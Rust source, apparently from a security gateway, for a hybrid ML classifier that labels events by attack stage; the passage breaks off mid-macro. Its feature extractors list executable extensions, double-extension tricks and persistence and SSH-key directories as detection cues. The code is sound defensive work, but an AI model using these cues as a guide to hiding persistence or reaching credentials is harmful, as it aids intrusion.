//! Zero-day stage classifier.
//!
//! The model is a hybrid ensemble over a structured document and explicit
//! structural features derived from one security event:
//!
//! * A sparse branch (multinomial logistic regression over character 2-5-grams
//!   of the event document) learns payload syntax and partial variants.
//! * A dense branch (167 structured features and a small ReLU MLP) learns
//!   explicit cues such as a double extension, a long DNS label or an encoded
//!   command. These cues generalise to unseen families where raw n-grams do not.
//! * The two class-probability distributions are combined as a weighted
//!   geometric mean (0.75 sparse, 0.25 dense).
//!
//! It predicts one of six stages: `normal`, `reachability`, `trigger`,
//! `execution`, `persistence` and `impact`. The model is one signal in the
//! zero-day judgment layer, not a replacement for rules. Its reliability is
//! capped in the exported bundle (at most 0.55), so a model-only signal cannot
//! pass the block threshold (80) and is limited to `hold` / review.
//!
//! The training project (`~/securitai-aitraining`) owns fitting and
//! calibration; this crate only verifies and runs the exported weights. The
//! document builder and structured feature extractor below are mirrored
//! exactly by the training script so parity fixtures can compare every branch
//! on each test run.

use securitai_core::{EventType, Evidence, Recommendation, SecurityEvent};
use securitai_risk::{AnalysisInput, AnalyzerError, AnalyzerOutput, RiskAnalyzer};
use serde::Deserialize;
use serde_json::json;
use std::collections::{HashMap, HashSet};

/// Stable identifier recorded in `analysis_source`.
pub const ZERODAY_ANALYZER_ID: &str = "ai-zeroday";

const EMBEDDED_MODEL: &str = include_str!("../../../models/ai-zeroday/model.json");

const MODEL_SCHEMA: u32 = 2;
const MODEL_KIND: &str = "zeroday-hybrid-ensemble";
const STRUCTURED_FEATURE_SCHEMA: &str = "zeroday-structured-v2";
const STRUCTURED_FEATURE_COUNT: usize = 167;

const STAGES: [&str; 6] = [
    "normal",
    "reachability",
    "trigger",
    "execution",
    "persistence",
    "impact",
];
const DOC_EXTENSIONS: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "odt", "csv", "jpg", "jpeg",
    "png", "gif", "zip", "rar", "7z", "mp3", "mp4",
];
const EXEC_EXTENSIONS: &[&str] = &[
    "sh", "bash", "zsh", "ksh", "py", "pl", "rb", "js", "jar", "app", "command", "exe", "scr",
    "bat", "cmd", "ps1", "vbs", "hta", "lnk", "bin", "run", "com", "pif", "msi",
];
const SCRIPT_EXTENSIONS: &[&str] = &[
    "sh", "bash", "zsh", "ksh", "py", "pl", "rb", "js", "ps1", "vbs", "bat", "cmd", "command",
    "scr", "hta",
];
const BIN_EXTENSIONS: &[&str] = &["exe", "bin", "jar", "app", "msi", "com", "pif", "run"];
const MAX_DOC_CHARS: usize = 2048;
const MAX_MODEL_RELIABILITY: f64 = 0.55;

const HTTP_FEATURE_COUNT: usize = 69;
const FILE_FEATURE_COUNT: usize = 20;
const NETWORK_FEATURE_COUNT: usize = 13;
const PROCESS_FEATURE_COUNT: usize = 37;
const DNS_FEATURE_COUNT: usize = 13;
const BEHAVIOR_FEATURE_COUNT: usize = 6;
const _: () = assert!(
    9 + HTTP_FEATURE_COUNT
        + FILE_FEATURE_COUNT
        + NETWORK_FEATURE_COUNT
        + PROCESS_FEATURE_COUNT
        + DNS_FEATURE_COUNT
        + BEHAVIOR_FEATURE_COUNT
        == STRUCTURED_FEATURE_COUNT
);

#[derive(Debug, thiserror::Error)]
pub enum ZeroDayError {
    #[error("invalid embedded zero-day model: {0}")]
    Model(#[from] serde_json::Error),
    #[error("invalid embedded zero-day model: {0}")]
    Invalid(&'static str),
    #[error("invalid zero-day parity fixture: {0}")]
    Fixture(serde_json::Error),
}

#[derive(Debug, Clone, Deserialize)]
struct SparseModel {
    ngram_min: usize,
    ngram_max: usize,
    bias: HashMap<String, f64>,
    weights: HashMap<String, HashMap<String, f64>>,
}

#[derive(Debug, Clone, Deserialize)]
struct DenseLayer {
    weights: Vec<Vec<f64>>,
    bias: Vec<f64>,
}

#[derive(Debug, Clone, Deserialize)]
struct DenseModel {
    #[serde(default)]
    feature_schema: Option<String>,
    input_dim: usize,
    #[serde(default)]
    hidden_activation: Option<String>,
    #[serde(default)]
    output_activation: Option<String>,
    mean: Vec<f64>,
    scale: Vec<f64>,
    layers: Vec<DenseLayer>,
}

#[derive(Debug, Clone, Deserialize)]
struct EnsembleWeights {
    sparse_weight: f64,
    dense_weight: f64,
    #[serde(default = "default_log_floor")]
    log_floor: f64,
}

fn default_log_floor() -> f64 {
    1e-9
}

#[derive(Debug, Clone, Deserialize)]
struct ZeroDayModel {
    schema: u32,
    kind: String,
    model_version: String,
    #[serde(default)]
    trained_at: Option<String>,
    classes: Vec<String>,
    sparse: SparseModel,
    dense: DenseModel,
    ensemble: EnsembleWeights,
    threshold: f64,
    #[serde(default = "default_positive_risk")]
    positive_risk: f64,
    #[serde(default = "default_positive_confidence")]
    positive_confidence: f64,
    reliability: f64,
}

fn default_positive_risk() -> f64 {
    100.0
}

fn default_positive_confidence() -> f64 {
    0.75
}

impl ZeroDayModel {
    fn from_embedded() -> Result<Self, ZeroDayError> {
        let model: Self = serde_json::from_str(EMBEDDED_MODEL)?;
        if model.schema != MODEL_SCHEMA || model.kind != MODEL_KIND {
            return Err(ZeroDayError::Invalid(
                "expected schema 2 and kind zeroday-hybrid-ensemble",
            ));
        }
        if model.model_version.is_empty() || model.classes.len() < 2 {
            return Err(ZeroDayError::Invalid(
                "model version and classes must not be empty",
            ));
        }
        if !model.classes.iter().any(|class| class == "normal")
            || !model
                .classes
                .iter()
                .all(|class| STAGES.contains(&class.as_str()))
            || model.classes.len() != STAGES.len()
        {
            return Err(ZeroDayError::Invalid(
                "classes must be the six known zero-day stages",
            ));
        }
        if model.sparse.ngram_min == 0
            || model.sparse.ngram_max < model.sparse.ngram_min
            || model.sparse.ngram_max > 8
        {
            return Err(ZeroDayError::Invalid("invalid ngram range"));
        }
        if !model.sparse.bias.values().all(|value| value.is_finite())
            || !model.sparse.weights.values().all(|map| {
                map.values().all(|value| value.is_finite()) && map.keys().all(|key| !key.is_empty())
            })
        {
            return Err(ZeroDayError::Invalid("a weight or bias is not finite"));
        }
        if model
            .sparse
            .weights
            .keys()
            .any(|class| !model.classes.contains(class))
        {
            return Err(ZeroDayError::Invalid(
                "weights refer to a class outside the model",
            ));
        }
        if model.dense.input_dim != STRUCTURED_FEATURE_COUNT
            || model.dense.mean.len() != model.dense.input_dim
            || model.dense.scale.len() != model.dense.input_dim
        {
            return Err(ZeroDayError::Invalid(
                "dense input dimension does not match the structured feature schema",
            ));
        }
        if model
            .dense
            .feature_schema
            .as_deref()
            .is_some_and(|schema| schema != STRUCTURED_FEATURE_SCHEMA)
        {
            return Err(ZeroDayError::Invalid("unexpected dense feature schema"));
        }
        if model
            .dense
            .hidden_activation
            .as_deref()
            .is_some_and(|activation| activation != "relu")
            || model
                .dense
                .output_activation
                .as_deref()
                .is_some_and(|activation| activation != "softmax")
        {
            return Err(ZeroDayError::Invalid(
                "unsupported dense activation; expected relu and softmax",
            ));
        }
        if !model.dense.mean.iter().all(|value| value.is_finite())
            || model
                .dense
                .scale
                .iter()
                .any(|value| !value.is_finite() || value.abs() < 1e-12)
        {
            return Err(ZeroDayError::Invalid(
                "dense scaler values are not finite or scale is zero",
            ));
        }
        if model.dense.layers.len() < 2 {
            return Err(ZeroDayError::Invalid(
                "dense model needs at least one hidden layer and an output layer",
            ));
        }
        let mut input_width = model.dense.input_dim;
        for layer in &model.dense.layers {
            if layer.weights.is_empty()
                || layer.weights.len() != layer.bias.len()
                || layer.weights.iter().any(|row| row.len() != input_width)
            {
                return Err(ZeroDayError::Invalid(
                    "dense layer shapes are not consistent",
                ));
            }
            if layer
                .weights
                .iter()
                .flatten()
                .any(|value| !value.is_finite())
                || layer.bias.iter().any(|value| !value.is_finite())
            {
                return Err(ZeroDayError::Invalid(
                    "a dense weight or bias is not finite",
                ));
            }
            input_width = layer.weights.len();
        }
        if input_width != model.classes.len() {
            return Err(ZeroDayError::Invalid(
                "dense output width does not match the class count",
            ));
        }
        if !model.ensemble.sparse_weight.is_finite()
            || !model.ensemble.dense_weight.is_finite()
            || model.ensemble.sparse_weight <= 0.0
            || model.ensemble.dense_weight <= 0.0
        {
            return Err(ZeroDayError::Invalid("invalid ensemble weights"));
        }
        if !(0.0..1.0).contains(&model.ensemble.log_floor) || model.ensemble.log_floor <= 0.0 {
            return Err(ZeroDayError::Invalid(
                "ensemble log floor must be in (0, 1)",
            ));
        }
        if !(0.0..=1.0).contains(&model.threshold)
            || !(0.0..=100.0).contains(&model.positive_risk)
            || !(0.0..=1.0).contains(&model.positive_confidence)
            || !(0.0..=MAX_MODEL_RELIABILITY + 1e-9).contains(&model.reliability)
        {
            return Err(ZeroDayError::Invalid(
                "model parameters are outside their valid ranges",
            ));
        }
        Ok(model)
    }

    fn normal_index(&self) -> usize {
        self.classes
            .iter()
            .position(|class| class == "normal")
            .unwrap_or(0)
    }
}

#[derive(Debug, Clone)]
pub struct ZeroDayScore {
    pub attack_probability: f64,
    pub sparse_attack_probability: f64,
    pub dense_attack_probability: f64,
    pub stage: String,
    pub stage_source: &'static str,
    pub stage_source_probability: f64,
    pub stage_probabilities: Vec<(String, f64)>,
    pub matched_features: usize,
    pub document_bytes: usize,
}

/// Compact sparse weight table: one lookup returns all six class weights.
#[derive(Debug, Clone)]
struct SparseLookup {
    weights: HashMap<String, [f64; 6]>,
    bias: [f64; 6],
}

/// The embedded zero-day hybrid classifier.
#[derive(Debug, Clone)]
pub struct ZeroDayAnalyzer {
    model: ZeroDayModel,
    sparse: SparseLookup,
}

impl ZeroDayAnalyzer {
    pub fn from_embedded() -> Result<Self, ZeroDayError> {
        let mut model = ZeroDayModel::from_embedded()?;
        let mut dense_weights: HashMap<String, [f64; 6]> = HashMap::new();
        for (class_index, class) in model.classes.iter().enumerate() {
            if let Some(weights) = model.sparse.weights.get(class) {
                for (gram, weight) in weights {
                    dense_weights.entry(gram.clone()).or_insert([0.0; 6])[class_index] = *weight;
                }
            }
        }
        let mut bias = [0.0; 6];
        for (class_index, class) in model.classes.iter().enumerate() {
            bias[class_index] = model.sparse.bias.get(class).copied().unwrap_or(0.0);
        }
        // The nested per-class maps are no longer needed after this compact
        // table is built; dropping them saves memory in long-lived gateways.
        model.sparse.weights.clear();
        model.sparse.weights.shrink_to_fit();
        Ok(Self {
            model,
            sparse: SparseLookup {
                weights: dense_weights,
                bias,
            },
        })
    }

    pub fn model_version(&self) -> &str {
        &self.model.model_version
    }

    pub fn trained_at(&self) -> Option<&str> {
        self.model.trained_at.as_deref()
    }

    pub fn threshold(&self) -> f64 {
        self.model.threshold
    }

    pub fn stages(&self) -> &[String] {
        &self.model.classes
    }

    /// Sparse branch: multinomial logistic regression over character n-grams.
    /// Returns probabilities aligned with `classes` and the number of
    /// vocabulary n-grams present in the document.
    ///
    /// The hot path borrows n-grams as slices of one normalized document and
    /// performs one table lookup per unique n-gram. The earlier implementation
    /// allocated a String for every n-gram and looked up six separate maps.
    fn sparse_probabilities(&self, document: &str) -> (Vec<f64>, usize) {
        let normalized = crate::semantic::normalize(document);
        let mut boundaries: Vec<usize> = normalized
            .char_indices()
            .map(|(byte_index, _)| byte_index)
            .collect();
        boundaries.push(normalized.len());
        let char_count = boundaries.len() - 1;
        let min_size = self.model.sparse.ngram_min;
        let max_size = self.model.sparse.ngram_max.min(char_count);
        let mut seen: HashSet<&str> = HashSet::with_capacity(char_count.min(2048));
        let mut sums = [0.0f64; 6];
        let mut selected = 0usize;
        for size in min_size..=max_size {
            let last_start = char_count - size;
            for start in 0..=last_start {
                let gram = &normalized[boundaries[start]..boundaries[start + size]];
                if !seen.insert(gram) {
                    continue;
                }
                if let Some(weights) = self.sparse.weights.get(gram) {
                    selected += 1;
                    for (sum, weight) in sums.iter_mut().zip(weights) {
                        *sum += weight;
                    }
                }
            }
        }
        let norm = (selected.max(1) as f64).sqrt();
        let scores: Vec<f64> = (0..6)
            .map(|class| self.sparse.bias[class] + sums[class] / norm)
            .collect();
        (softmax(&scores), selected)
    }

    /// Dense branch: standardised structured features through an MLP.
    fn dense_probabilities_from_features(&self, features: &[f64]) -> Vec<f64> {
        debug_assert_eq!(features.len(), self.model.dense.input_dim);
        let dense = &self.model.dense;
        let mut activations: Vec<f64> = features
            .iter()
            .enumerate()
            .map(|(index, value)| (value - dense.mean[index]) / dense.scale[index])
            .collect();
        let layer_count = dense.layers.len();
        for (layer_index, layer) in dense.layers.iter().enumerate() {
            let mut next = Vec::with_capacity(layer.weights.len());
            for (neuron, weights) in layer.weights.iter().enumerate() {
                let sum = weights
                    .iter()
                    .zip(&activations)
                    .map(|(weight, value)| weight * value)
                    .sum::<f64>()
                    + layer.bias[neuron];
                if layer_index + 1 < layer_count {
                    next.push(sum.max(0.0));
                } else {
                    next.push(sum);
                }
            }
            activations = next;
        }
        softmax(&activations)
    }

    fn dense_probabilities(&self, event: &SecurityEvent) -> Vec<f64> {
        let features = structured_features(event);
        self.dense_probabilities_from_features(&features)
    }

    /// Weighted geometric mean of the two branches' class probabilities.
    fn ensemble_probabilities(&self, sparse: &[f64], dense: &[f64]) -> Vec<f64> {
        let floor = self.model.ensemble.log_floor;
        let logs: Vec<f64> = sparse
            .iter()
            .zip(dense)
            .map(|(sparse_probability, dense_probability)| {
                self.model.ensemble.sparse_weight * sparse_probability.max(floor).ln()
                    + self.model.ensemble.dense_weight * dense_probability.max(floor).ln()
            })
            .collect();
        softmax(&logs)
    }

    /// Full score with branch-level diagnostics behind the stage and verdict.
    pub fn score_details(&self, event: &SecurityEvent) -> ZeroDayScore {
        let document = event_document(event);
        let (sparse, selected) = self.sparse_probabilities(&document);
        let dense = self.dense_probabilities(event);
        let ensemble = self.ensemble_probabilities(&sparse, &dense);
        let normal = self.model.normal_index();
        let attack_probability =
            (1.0 - ensemble.get(normal).copied().unwrap_or(0.0)).clamp(0.0, 1.0);
        let sparse_attack = (1.0 - sparse.get(normal).copied().unwrap_or(0.0)).clamp(0.0, 1.0);
        let dense_attack = (1.0 - dense.get(normal).copied().unwrap_or(0.0)).clamp(0.0, 1.0);
        // HTTP stage labels come from the payload-aware sparse branch; other
        // event types use the structural dense branch. Detection always uses
        // the ensemble.
        let (stage_source, stage_branch) = if matches!(
            event.event_type,
            EventType::HttpRequest | EventType::ApiRequest
        ) {
            ("sparse", &sparse)
        } else {
            ("dense", &dense)
        };
        let stage_index = stage_branch
            .iter()
            .enumerate()
            .filter(|(index, _)| *index != normal)
            .max_by(|(_, left), (_, right)| left.total_cmp(right))
            .map(|(index, _)| index)
            .unwrap_or(normal);
        let stage = self
            .model
            .classes
            .get(stage_index)
            .cloned()
            .unwrap_or_else(|| "normal".to_string());
        let stage_source_probability = stage_branch.get(stage_index).copied().unwrap_or(0.0);
        let stage_probabilities = self
            .model
            .classes
            .iter()
            .cloned()
            .zip(ensemble.iter().copied())
            .collect();
        ZeroDayScore {
            attack_probability,
            sparse_attack_probability: sparse_attack,
            dense_attack_probability: dense_attack,
            stage,
            stage_source,
            stage_source_probability,
            stage_probabilities,
            matched_features: selected,
            document_bytes: document.len(),
        }
    }

    /// Returns `(attack_probability, stage, stage_probabilities, matched)`.
    pub fn score_event(&self, event: &SecurityEvent) -> (f64, String, Vec<(String, f64)>, usize) {
        let score = self.score_details(event);
        (
            score.attack_probability,
            score.stage,
            score.stage_probabilities,
            score.matched_features,
        )
    }
}

fn softmax(scores: &[f64]) -> Vec<f64> {
    let max = scores.iter().copied().fold(f64::NEG_INFINITY, f64::max);
    let exps: Vec<f64> = scores.iter().map(|score| (score - max).exp()).collect();
    let total: f64 = exps.iter().sum();
    if total > 0.0 {
        exps.into_iter().map(|value| value / total).collect()
    } else {
        vec![0.0; scores.len()]
    }
}

impl RiskAnalyzer for ZeroDayAnalyzer {
    fn id(&self) -> &'static str {
        ZERODAY_ANALYZER_ID
    }

    fn reliability(&self) -> f32 {
        self.model.reliability as f32
    }

    fn analyze(&self, input: &AnalysisInput<'_>) -> Result<AnalyzerOutput, AnalyzerError> {
        if !applies_to(input.event) {
            return Ok(AnalyzerOutput::new(0.0, 0.0, 1.0));
        }
        let document = event_document(input.event);
        if document.is_empty() {
            return Ok(AnalyzerOutput::new(0.0, 0.0, 1.0));
        }
        let score = self.score_details(input.event);
        let positive = score.attack_probability >= self.model.threshold;
        let stage_map: serde_json::Map<String, serde_json::Value> = score
            .stage_probabilities
            .iter()
            .map(|(name, probability)| (name.clone(), json!(probability)))
            .collect();
        let detail = json!({
            "engine": MODEL_KIND,
            "model_id": ZERODAY_ANALYZER_ID,
            "model_version": self.model.model_version,
            "probability_attack": score.attack_probability,
            "sparse_probability_attack": score.sparse_attack_probability,
            "dense_probability_attack": score.dense_attack_probability,
            "threshold": self.model.threshold,
            "stage": score.stage,
            "stage_source": score.stage_source,
            "stage_source_probability": score.stage_source_probability,
            "positive": positive,
            "stage_probabilities": stage_map,
            "matched_features": score.matched_features,
            "document_bytes": score.document_bytes,
            "dense_feature_dim": self.model.dense.input_dim,
            "reliability_cap": MAX_MODEL_RELIABILITY,
        });
        // Below the calibrated threshold the model abstains. A score just
        // under the boundary is not a weak attack signal: treating it as one
        // made ordinary queries with a 0.97 attack probability reach the hold
        // band. Only a calibrated positive contributes risk and confidence.
        if !positive {
            return Ok(AnalyzerOutput::new(0.0, 0.0, 1.0)
                .with_detail(detail)
                .with_recommendation(Recommendation::Allow));
        }
        let risk = self.model.positive_risk.clamp(0.0, 100.0) as f32;
        let confidence = score.attack_probability.max(self.model.positive_confidence) as f32;
        let evidence = vec![
            Evidence::new(
                format!("{ZERODAY_ANALYZER_ID}:stage"),
                format!(
                    "hybrid zero-day model predicted '{}' (stage_risk, p_attack={:.4}, threshold={:.4})",
                    score.stage, score.attack_probability, self.model.threshold
                ),
                confidence,
            ),
            Evidence::new(
                format!("{ZERODAY_ANALYZER_ID}:model"),
                format!(
                    "{} hybrid sparse+dense stage model {}",
                    self.model.model_version,
                    self.model.trained_at.as_deref().unwrap_or("unknown")
                ),
                1.0,
            ),
        ];
        Ok(AnalyzerOutput::new(risk, confidence, 1.0 - confidence)
            .with_evidence(evidence)
            .with_detail(detail)
            .with_recommendation(Recommendation::Review))
    }
}

/// True for event types the stage model was trained on. Other event types
/// abstain instead of receiving a meaningless score. API requests are left to
/// the HTTP semantic model and the rules: their JSON bodies teach a n-gram
/// learner the serialisation schema rather than the attack payload.
pub fn applies_to(event: &SecurityEvent) -> bool {
    matches!(
        event.event_type,
        EventType::FileCreated
            | EventType::FileModified
            | EventType::ProcessExecution
            | EventType::ProcessCreated
            | EventType::HttpRequest
            | EventType::NetworkConnection
            | EventType::DnsQuery
            | EventType::SystemBehavior
    )
}

fn normalize(value: &str, cap: usize) -> String {
    value
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
        .to_lowercase()
        .chars()
        .take(cap)
        .collect()
}

fn path_basename(path: &str) -> String {
    let normalized = path.replace('\\', "/");
    let name = normalized.rsplit('/').next().unwrap_or("").to_lowercase();
    let mut out = String::new();
    for ch in name.chars() {
        if ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-') {
            out.push(ch);
        } else {
            out.push('_');
        }
    }
    let out: String = out.chars().take(64).collect();
    if out.is_empty() {
        "_".to_string()
    } else {
        out
    }
}

fn extension(path: &str) -> String {
    let normalized = path.replace('\\', "/");
    let name = normalized.rsplit('/').next().unwrap_or("").to_lowercase();
    let Some((_, ext)) = name.rsplit_once('.') else {
        return "none".to_string();
    };
    let length = ext.chars().count();
    if (1..=8).contains(&length) && ext.chars().all(|ch| ch.is_ascii_alphanumeric()) {
        ext.to_string()
    } else {
        "none".to_string()
    }
}

fn double_extension(path: &str) -> &'static str {
    let normalized = path.replace('\\', "/");
    let name = normalized.rsplit('/').next().unwrap_or("").to_lowercase();
    let parts: Vec<&str> = name.split('.').collect();
    if parts.len() >= 3
        && DOC_EXTENSIONS.contains(&parts[parts.len() - 2])
        && EXEC_EXTENSIONS.contains(&parts[parts.len() - 1])
    {
        "yes"
    } else {
        "no"
    }
}

fn dir_class(path: &str) -> &'static str {
    let p = path.replace('\\', "/").to_lowercase();
    for (fragment, label) in [
        ("/library/launchagents/", "launchagents"),
        ("/library/launchdaemons/", "launchdaemons"),
        ("/etc/systemd/", "systemd"),
        ("/var/spool/cron", "cron"),
        ("/etc/cron", "cron"),
        ("/.ssh/", "ssh"),
        ("/downloads/", "downloads"),
        ("/desktop/", "desktop"),
        ("/documents/", "documents"),
        ("/tmp/", "tmp"),
        ("/var/tmp/", "tmp"),
        ("/var/folders/", "tmp"),
        ("/usr/bin/", "system_bin"),
        ("/usr/sbin/", "system_bin"),
        ("/bin/", "system_bin"),
        ("/sbin/", "system_bin"),
    ] {
        if p.contains(fragment) {
            return label;
        }
    }
    if p.starts_with("/users/") || p.starts_with("/home/") || p.contains("/application support/") {
        "home"
    } else {
        "other"
    }
}

fn port_class(port: i64) -> &'static str {
    match port {
        80 | 443 | 8080 | 8443 => "web",
        22 | 53 | 25 | 587 | 993 | 995 | 3306 | 5432 | 6379 => "service",
        value if value > 0 && value < 1024 => "low",
        value if value <= 0 => "none",
        _ => "high",
    }
}

fn addr_class(addr: &str) -> &'static str {
    let a = addr.to_lowercase();
    if a == "localhost" || a == "::1" || a.starts_with("127.") {
        return "loopback";
    }
    if a.starts_with("10.") || a.starts_with("192.168.") {
        return "private";
    }
    if a.starts_with("172.") {
        if let Some(second) = a.split('.').nth(1).and_then(|part| part.parse::<u8>().ok()) {
            if (16..=31).contains(&second) {
                return "private";
            }
        }
    }
    if a.starts_with("192.0.2.") || a.starts_with("198.51.100.") || a.starts_with("203.0.113.") {
        return "documentation";
    }
    if a.is_empty() {
        return "unknown";
    }
    "public"
}

fn feature_text(event: &SecurityEvent, keys: &[&str]) -> String {
    keys.iter()
        .find_map(|key| event.feature(key))
        .map(|value| match value {
            serde_json::Value::String(text) => text.clone(),
            serde_json::Value::Number(number) => number.to_string(),
            _ => String::new(),
        })
        .unwrap_or_default()
}

fn cap_chars(value: &str, cap: usize) -> String {
    value.chars().take(cap).collect()
}

fn hex_digit(byte: u8) -> Option<u8> {
    match byte {
        b'0'..=b'9' => Some(byte - b'0'),
        b'A'..=b'F' => Some(byte - b'A' + 10),
        b'a'..=b'f' => Some(byte - b'a' + 10),
        _ => None,
    }
}

/// Percent-decodes a URL component. `plus` turns `+` into a space (query
/// strings). The training script mirrors this exact byte loop.
fn decode_url_component(input: &str, plus: bool) -> String {
    let bytes = input.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut index = 0;
    while index < bytes.len() {
        let byte = bytes[index];
        if plus && byte == b'+' {
            out.push(b' ');
            index += 1;
        } else if byte == b'%' && index + 2 < bytes.len() {
            match (hex_digit(bytes[index + 1]), hex_digit(bytes[index + 2])) {
                (Some(high), Some(low)) => {
                    out.push(high * 16 + low);
                    index += 3;
                }
                _ => {
                    out.push(byte);
                    index += 1;
                }
            }
        } else {
            out.push(byte);
            index += 1;
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Builds the model input document. The training script mirrors every branch.
pub fn event_document(event: &SecurityEvent) -> String {
    let event_type = event.event_type.as_str();
    let document = match event.event_type {
        EventType::HttpRequest | EventType::ApiRequest => {
            let method = normalize(event.feature_str("method").unwrap_or("get"), 16);
            let method = if method.is_empty() {
                "get".to_string()
            } else {
                method
            };
            let raw_path = event.feature_str("path").unwrap_or("").to_string();
            let mut raw_query = event.feature_str("query").unwrap_or("").to_string();
            let raw_base = match raw_path.split_once('?') {
                Some((base, embedded)) => {
                    raw_query = embedded.to_string();
                    base.to_string()
                }
                None => raw_path,
            };
            let base_path = normalize(&decode_url_component(&raw_base, false), 512);
            let query = normalize(&decode_url_component(&raw_query, true), 512);
            let mut path = base_path;
            if !query.is_empty() && !path.contains('?') {
                path = cap_chars(&format!("{path}?{query}"), 512);
            }
            let body_source = feature_text(event, &["body", "request_body", "semantic"]);
            let body = normalize(&body_source, 1024);
            if path.is_empty() {
                let url = normalize(event.feature_str("url").unwrap_or(""), 512);
                path = url
                    .split_once("://")
                    .map(|(_, rest)| rest.to_string())
                    .unwrap_or(url);
            }
            format!("event http method {method} path {path} body {body}")
        }
        EventType::ProcessExecution | EventType::ProcessCreated => {
            let path = event
                .feature_str("path")
                .or_else(|| event.feature_str("executable"))
                .unwrap_or("");
            let arguments = normalize(event.feature_str("arguments").unwrap_or(""), 512);
            format!(
                "event process op {event_type} exe {} ext {} dir {} double_ext {} args {arguments}",
                path_basename(path),
                extension(path),
                dir_class(path),
                double_extension(path)
            )
        }
        EventType::FileCreated | EventType::FileModified => {
            let path = event.feature_str("path").unwrap_or("");
            format!(
                "event file op {event_type} ext {} dir {} double_ext {} name {}",
                extension(path),
                dir_class(path),
                double_extension(path),
                path_basename(path)
            )
        }
        EventType::NetworkConnection => {
            let proto = normalize(event.feature_str("protocol").unwrap_or("unknown"), 16);
            let proto = if proto.is_empty() {
                "unknown".to_string()
            } else {
                proto
            };
            let port = event.feature_i64("remote_port").unwrap_or(0);
            let addr = event
                .feature_str("remote_address")
                .or_else(|| event.feature_str("remote_host"))
                .unwrap_or("");
            let state = normalize(event.feature_str("state").unwrap_or("unknown"), 16);
            let state = if state.is_empty() {
                "unknown".to_string()
            } else {
                state
            };
            format!(
                "event network proto {proto} port {port} port_class {} addr_class {} state {state}",
                port_class(port),
                addr_class(addr)
            )
        }
        EventType::DnsQuery => {
            let raw = event.feature_str("query").unwrap_or("");
            let query = normalize(raw, 128);
            let qlen = event
                .feature_i64("query_len")
                .unwrap_or(raw.chars().count() as i64);
            let labels: Vec<&str> = raw.split('.').filter(|part| !part.is_empty()).collect();
            let nlabels = labels.len().min(20);
            let longest = labels
                .iter()
                .map(|part| part.chars().count())
                .max()
                .unwrap_or(0);
            let bucket = if qlen <= 32 {
                "short"
            } else if qlen <= 63 {
                "medium"
            } else if qlen <= 127 {
                "long"
            } else {
                "very_long"
            };
            let long_label = if longest >= 48 { "yes" } else { "no" };
            let tld = labels
                .last()
                .map(|label| normalize(label, 16))
                .unwrap_or_else(|| "none".to_string());
            format!(
                "event dns labels {nlabels} qlen_bucket {bucket} long_label {long_label} tld {tld} query {query}"
            )
        }
        EventType::SystemBehavior => {
            let raw_name = normalize(event.feature_str("behavior").unwrap_or("unknown"), 48);
            let name = if raw_name.is_empty() {
                "unknown".to_string()
            } else {
                raw_name
            };
            let count = event.feature_i64("count").unwrap_or(0);
            let bucket = if count <= 0 {
                "zero"
            } else if count <= 5 {
                "low"
            } else if count <= 20 {
                "medium"
            } else {
                "high"
            };
            format!("event behavior name {name} count_bucket {bucket} count {count}")
        }
        _ => format!("event other kind {event_type}"),
    };
    normalize(&document, MAX_DOC_CHARS)
}

// ------------------------------------------------------------------------- //
// Structured features (mirrors `_structured_parts` in train_zeroday.py)
// ------------------------------------------------------------------------- //

fn s_first_nonempty(event: &SecurityEvent, keys: &[&str]) -> String {
    for key in keys {
        if let Some(value) = event.feature(key) {
            let text = match value {
                serde_json::Value::String(text) => text.clone(),
                serde_json::Value::Number(number) => number.to_string(),
                _ => String::new(),
            };
            if !text.is_empty() {
                return text;
            }
        }
    }
    String::new()
}

fn s_basename(path: &str) -> String {
    path.replace('\\', "/")
        .rsplit('/')
        .next()
        .unwrap_or("")
        .to_lowercase()
}

fn s_extension(path: &str) -> String {
    let name = s_basename(path);
    let Some((_, ext)) = name.rsplit_once('.') else {
        return "none".to_string();
    };
    let length = ext.chars().count();
    if (1..=8).contains(&length) && ext.chars().all(|ch| ch.is_alphanumeric()) {
        ext.to_string()
    } else {
        "none".to_string()
    }
}

fn s_double_extension(path: &str) -> f64 {
    let name = s_basename(path);
    let parts: Vec<&str> = name.split('.').collect();
    if parts.len() >= 3
        && DOC_EXTENSIONS.contains(&parts[parts.len() - 2])
        && EXEC_EXTENSIONS.contains(&parts[parts.len() - 1])
    {
        1.0
    } else {
        0.0
    }
}

fn s_dir_class(path: &str) -> &'static str {
    let p = path.replace('\\', "/").to_lowercase();
    for (fragment, label) in [
        ("/library/launchagents/", "launchagents"),
        ("/library/launchdaemons/", "launchdaemons"),
        ("/etc/systemd/", "systemd"),
        ("/var/spool/cron", "cron"),
        ("/etc/cron", "cron"),
        ("/.ssh/", "ssh"),
        ("/downloads/", "downloads"),
        ("/desktop/", "desktop"),
        ("/documents/", "documents"),
        ("/tmp/", "tmp"),
        ("/var/tmp/", "tmp"),
        ("/var/folders/", "tmp"),
        ("/usr/bin/", "system_bin"),
        ("/usr/sbin/", "system_bin"),
        ("/bin/", "system_bin"),
        ("/sbin/", "system_bin"),
    ] {
        if p.contains(fragment) {
            return label;
        }
    }
    if p.starts_with("/users/") || p.starts_with("/home/") || p.contains("/application support/") {
        "home"
    } else {
        "other"
    }
}

fn s_addr_class(addr: &str) -> &'static str {
    let a = addr.to_lowercase();
    if a == "localhost" || a == "::1" || a.starts_with("127.") {
        return "loopback";
    }
    if a.starts_with("10.") || a.starts_with("192.168.") {
        return "private";
    }
    if a.starts_with("172.") {
        if let Some(second) = a.split('.').nth(1).and_then(|part| part.parse::<u8>().ok()) {
            if (16..=31).contains(&second) {
                return "private";
            }
        }
    }
    if a.starts_with("192.0.2.") || a.starts_with("198.51.100.") || a.starts_with("203.0.113.") {
        return "documentation";
    }
    if a.is_empty() {
        "unknown"
    } else {
        "public"
    }
}

fn parse_i64_feature(event: &SecurityEvent, key: &str) -> i64 {
    event
        .feature_i64(key)
        .or_else(|| s_first_nonempty(event, &[key]).trim().parse::<i64>().ok())
        .unwrap_or(0)
}

/// Builds the 167 structured features consumed by the dense MLP branch.
/// The order and arithmetic mirror `_structured_parts` in the training script.
pub fn structured_features(event: &SecurityEvent) -> Vec<f64> {
    let mut features = vec![0.0f64; STRUCTURED_FEATURE_COUNT];
    let mut idx = 0usize;
    macro_rules! push {
        ($value:expr) => {{
